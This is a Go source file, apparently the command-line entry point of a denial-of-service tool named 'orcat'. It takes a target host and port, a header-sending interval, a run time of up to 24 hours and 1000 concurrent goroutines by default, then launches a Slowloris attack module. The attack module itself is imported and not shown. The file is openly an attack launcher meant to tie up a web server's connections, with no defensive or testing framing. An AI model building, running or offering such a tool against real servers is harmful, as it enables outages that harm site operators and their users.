package main

import (
	"flag"
	"fmt"
	"strings"
	"time"

	"github.com/qxbao/orcat/modules/slowloris"
	"github.com/qxbao/orcat/utils"
	"github.com/qxbao/orcat/utils/models"
)

func main() {
	host := flag.String("host", "", "target host (domain or IP)")
	port := flag.Int("port", -1, "target port")
	method := flag.String("method", "slowloris", "Attack method to use")
	interval := flag.Duration("interval", 15 * time.Second, "interval between sending header chunks for Slowloris (e.g. 500ms, 2s)")
	max := flag.Duration("max", 24 * time.Hour, "maximum duration to run the probe")
	useTLS := flag.Bool("tls", true, "use TLS (HTTPS)")
	skipTLS := flag.Bool("skip-tls", false, "skip TLS certificate verification")
	origHost := flag.String("hostheader", "", "Host header value (default = host)")
	sni := flag.String("sni", "", "SNI server name (if connecting to IP but want SNI)")
	dialTimeout := flag.Duration("dial-timeout", 10*time.Second, "dial timeout")
	nThread := flag.Int("nthread", 1000, "number of concurrent threads/goroutines to use")
	flag.Parse()

	config := utils.NewConfig(
		host, port, method, origHost, sni, interval, max, useTLS, skipTLS, dialTimeout, nThread,
	)
	var attack models.AttackInterface
	switch strings.ToLower(*config.Method) {
		case "slowloris":
			attack = slowloris.New(config)
		default:
			fmt.Printf("Unsupported attack method: %s\n", *config.Method)
			return
	}
	attack.Start()
}